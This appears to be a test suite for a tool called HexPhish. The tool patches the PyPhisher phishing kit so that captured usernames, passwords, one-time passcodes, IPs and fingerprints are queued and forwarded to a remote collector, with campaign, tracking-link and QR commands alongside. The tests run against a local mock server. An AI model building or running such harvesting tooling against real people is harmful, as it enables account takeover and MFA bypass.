"""Tests for HexPhish v2 Python features: OTP bridge, queue migration, new CLI commands."""
import contextlib
import io
import json
import os
import sqlite3
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))
sys.path.insert(0, str(Path(__file__).resolve().parent))

from hexphish import cli  # noqa: E402
from hexphish.bridge import Bridge, Queue, parse_credential  # noqa: E402
from mockserver import MockState, MockWorker  # noqa: E402


def run_cli(*argv):
    out, err = io.StringIO(), io.StringIO()
    with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
        code = cli.main(list(argv))
    return code, out.getvalue(), err.getvalue()


class BridgeV2Tests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.queue_path = Path(self.tmp.name) / "queue.db"
        self.state = MockState()

    def test_otp_parsing(self):
        parsed = parse_credential("[username]: bob@example.com\n[OTP]: 654321")
        self.assertEqual(parsed["username"], "bob@example.com")
        self.assertEqual(parsed["otp"], "654321")
        self.assertEqual(parsed["password"], "")
        parsed = parse_credential("[Email] : x@y.com\n[Password] : pw\n[Verification Code] : 112233")
        self.assertEqual(parsed["password"], "pw")
        self.assertEqual(parsed["otp"], "112233")

    def test_otp_and_meta_payload(self):
        with MockWorker(self.state) as worker:
            cfg = {
                "worker_url": worker.url, "ingest_token": "ingest-secret", "campaign": "camp",
                "target": "tgt", "source": "pyphisher", "queue_path": str(self.queue_path),
                "enabled": True, "flush_interval": 2, "timeout": 5,
            }
            bridge = Bridge(config=cfg)
            self.assertTrue(bridge.push_credential("[username]: bob@example.com\n[Password]: pw1\n[OTP]: 111222"))
            self.assertEqual(bridge.queue.pending_events()[0]["kind"], "credential")
            # OTP-only block → own kind
            self.assertTrue(bridge.push_credential("[username]: bob@example.com\n[OTP]: 333444"))
            self.assertTrue(bridge.push_raw("visit", "203.0.113.9", meta={"carrier": "Jio"}))
            pending = bridge.queue.pending_events()
            kinds = sorted(e["kind"] for e in pending)
            self.assertEqual(kinds, ["credential", "otp", "visit"])
            self.assertEqual(next(e for e in pending if e["kind"] == "otp")["otp"], "333444")

            result = bridge.flush()
            self.assertEqual(result["sent"], 3)
            otp_event = next(e for e in self.state.events if e["kind"] == "otp")
            self.assertEqual(otp_event["otp"], "333444")
            self.assertEqual(otp_event["username"], "bob@example.com")
            visit = next(e for e in self.state.events if e["kind"] == "visit")
            self.assertEqual(json.loads(visit["meta"]).get("carrier"), "Jio")
            cred = next(e for e in self.state.events if e["kind"] == "credential")
            self.assertEqual(cred["password"], "pw1")
            self.assertEqual(cred["otp"], "111222")

    def test_v1_queue_migration(self):
        conn = sqlite3.connect(self.queue_path)
        conn.execute("""
            CREATE TABLE queue (
                id INTEGER PRIMARY KEY AUTOINCREMENT, created_at TEXT NOT NULL, kind TEXT NOT NULL,
                campaign TEXT NOT NULL DEFAULT '', target TEXT NOT NULL DEFAULT '',
                username TEXT NOT NULL DEFAULT '', password TEXT NOT NULL DEFAULT '',
                ip TEXT NOT NULL DEFAULT '', raw TEXT NOT NULL DEFAULT '', source TEXT NOT NULL DEFAULT '',
                dedupe TEXT NOT NULL UNIQUE, attempts INTEGER NOT NULL DEFAULT 0,
                next_attempt_at REAL NOT NULL DEFAULT 0, sent INTEGER NOT NULL DEFAULT 0,
                sent_at TEXT NOT NULL DEFAULT '', last_error TEXT NOT NULL DEFAULT '')
        """)
        conn.execute("INSERT INTO queue (created_at, kind, username, password, dedupe) VALUES ('2026-01-01T00:00:00Z', 'credential', 'old', 'pw', 'd1')")
        conn.commit()
        conn.close()
        q = Queue(self.queue_path)
        cols = {row[1] for row in sqlite3.connect(self.queue_path).execute("PRAGMA table_info(queue)")}
        self.assertTrue({"otp", "variant", "fp", "meta"} <= cols)
        due = q.due()
        self.assertEqual(len(due), 1)
        self.assertEqual(due[0]["otp"], "")
        self.assertEqual(due[0]["username"], "old")


class CliV2Tests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)
        self.cwd = os.getcwd()
        os.chdir(self.root)
        self.addCleanup(os.chdir, self.cwd)
        self.state = MockState()

    def test_doctor_offline(self):
        code, out, _ = run_cli("doctor", "--offline", "--pyphisher-dir", str(self.root / "nope"))
        self.assertEqual(code, 1)  # no config yet
        self.assertIn("HexPhish doctor", out)
        self.assertIn("no hexphish.json", out)
        (self.root / "hexphish.json").write_text(json.dumps({
            "worker_url": "https://demo.workers.dev", "ingest_token": "tok", "admin_token": "adm",
        }), encoding="utf-8")
        (self.root / "pyphisher").mkdir()
        (self.root / "pyphisher" / "pyphisher.py").write_text(
            "# >>> HEXPHISH BRIDGE >>>\n# <<< HEXPHISH BRIDGE <<<\n", encoding="utf-8"
        )
        code, out, _ = run_cli("doctor", "--offline", "--pyphisher-dir", str(self.root / "pyphisher"))
        self.assertEqual(code, 0, out)
        self.assertIn("patched", out)
        self.assertIn("All critical checks passed", out)

    def test_doctor_online(self):
        with MockWorker(self.state) as worker:
            (self.root / "hexphish.json").write_text(json.dumps({
                "worker_url": worker.url, "ingest_token": "ingest-secret", "admin_token": "admin-secret",
            }), encoding="utf-8")
            code, out, _ = run_cli("doctor")
            self.assertEqual(code, 0, out)
            self.assertIn("ingest auth", out)
            self.assertIn("token accepted", out)
            self.assertIn("admin auth", out)
            # Wrong tokens → failures
            (self.root / "hexphish.json").write_text(json.dumps({
                "worker_url": worker.url, "ingest_token": "bad", "admin_token": "bad",
            }), encoding="utf-8")
            code, out, err = run_cli("doctor")
            self.assertEqual(code, 1)
            self.assertIn("INGEST_TOKEN rejected", out)
            self.assertIn("2 check(s) failed", err)

    def test_run_dry_run(self):
        (self.root / "hexphish.json").write_text(json.dumps({
            "worker_url": "https://demo.workers.dev", "ingest_token": "tok", "campaign": "c1", "target": "t1",
        }), encoding="utf-8")
        code, out, _ = run_cli("run", "--dry-run")
        self.assertEqual(code, 0)
        self.assertIn("Dry run", out)
        self.assertIn("patched", out)
        code, out, _ = run_cli("run", "--dry-run", "--no-patch", "--pyphisher-dir", str(self.root / "pp"))
        self.assertEqual(code, 0)
        self.assertIn("daemon", out)

    def test_run_starts_pyphisher_and_hooks(self):
        """End-to-end: fake pyphisher.py runs, hooks fire and cloud receives the capture."""
        with MockWorker(self.state) as worker:
            cfg_path = self.root / "hexphish.json"
            cfg_path.write_text(json.dumps({
                "worker_url": worker.url, "ingest_token": "ingest-secret", "admin_token": "admin-secret",
                "campaign": "camp", "target": "tgt",
            }), encoding="utf-8")
            pp = self.root / "pyphisher"
            (pp / "files").mkdir(parents=True)
            (pp / "pyphisher.py").write_text(
                "# Color snippets\n"
                "def waiter():\n"
                "    global is_ok\n"
                "    ipdata = cat(ip_file)\n"
                "    userdata = cat(cred_file)\n"
                "_hexphish_bridge_orig_waiter = None\n"
                "# Run the bridge inline to emulate a capture during the run\n"
                "import time\n"
                "time.sleep(0.2)\n"
                "if _hexphish_bridge:\n"
                "    print('hooked', bool(_hexphish_bridge.push_credential('[username]: run@example.com\\n[password]: pwrun')))\n"
                "    print('flushed', _hexphish_bridge.flush_now())\n"
                "raise SystemExit(0)\n",
                encoding="utf-8",
            )
            code, out, err = run_cli("run", "--pyphisher-dir", str(pp), "--config", str(cfg_path))
            self.assertEqual(code, 0, out + err)
            creds = [e for e in self.state.events if e["kind"] == "credential"]
            self.assertEqual(len(creds), 1, out + err)
            self.assertEqual(creds[0]["username"], "run@example.com")
            self.assertEqual(creds[0]["campaign"], "camp")

    def test_campaigns_qr_stats(self):
        with MockWorker(self.state) as worker:
            cfg = self.root / "hexphish.json"
            cfg.write_text(json.dumps({"worker_url": worker.url, "admin_token": "admin-secret"}), encoding="utf-8")
            code, out, _ = run_cli("campaigns", "create", "--name", "payroll-q1", "--description", "Q1 payroll", "--otp-mode", "--max-clicks", "50", "--template", "oauth")
            self.assertEqual(code, 0, out)
            self.assertIn("payroll-q1", out)
            self.assertIn("Per-campaign ingest token", out)
            code, out, _ = run_cli("campaigns", "list")
            self.assertEqual(code, 0)
            self.assertIn("payroll-q1", out)
            self.assertIn("otp=", out)
            code, out, _ = run_cli("campaigns", "list", "--json")
            data = json.loads(out)
            self.assertEqual(data["campaigns"][0]["otp_mode"], 1)
            self.assertEqual(data["campaigns"][0]["max_clicks"], 50)
            code, out, _ = run_cli("campaigns", "delete", "--name", "payroll-q1")
            self.assertEqual(code, 0)
            self.assertIn("Deleted campaign", out)

            # stats
            self.state.add_event({"kind": "open", "campaign": "payroll-q1"})
            self.state.add_event({"kind": "credential", "campaign": "payroll-q1", "username": "a", "password": "b"})
            code, out, _ = run_cli("stats", "--json")
            self.assertEqual(code, 0)
            data = json.loads(out)
            self.assertEqual(data["totals"]["credential"], 1)
            code, out, _ = run_cli("stats")
            self.assertEqual(code, 0)
            self.assertIn("Funnel:", out)
            self.assertIn("open→cred", out)
            self.assertIn("Top countries", out)

            # events accepts the new v2 kinds and prints the OTP column
            self.state.add_event({"kind": "otp", "campaign": "payroll-q1", "username": "a@example.com", "otp": "482913"})
            self.state.add_event({"kind": "fp", "campaign": "payroll-q1", "fp": "fp_0123456789abcdef"})
            code, out, err = run_cli("events", "--kind", "otp", "--json")
            self.assertEqual(code, 0, err)
            payload = json.loads(out)
            self.assertEqual([e["kind"] for e in payload["events"]], ["otp"])
            code, out, err = run_cli("events", "--kind", "fp", "--json")
            self.assertEqual(code, 0, err)
            self.assertEqual([e["kind"] for e in json.loads(out)["events"]], ["fp"])
            code, out, err = run_cli("events")
            self.assertEqual(code, 0, err)
            self.assertIn("OTP", out)
            self.assertIn("482913", out)
            self.assertIn("OTP=1", out)

            # QR (no download)
            code, out, _ = run_cli("qr", "--campaign", "payroll-q1", "--target", "alice@example.com")
            self.assertEqual(code, 0)
            self.assertIn("/track/click?c=payroll-q1&u=alice%40example.com", out)
            self.assertIn("api.qrserver.com", out)
            code, out, _ = run_cli("qr", "--campaign", "payroll-q1", "--pretty", "--tool", "login")
            self.assertIn(worker.url + "/c/payroll-q1", out)


if __name__ == "__main__":
    unittest.main(verbosity=2)
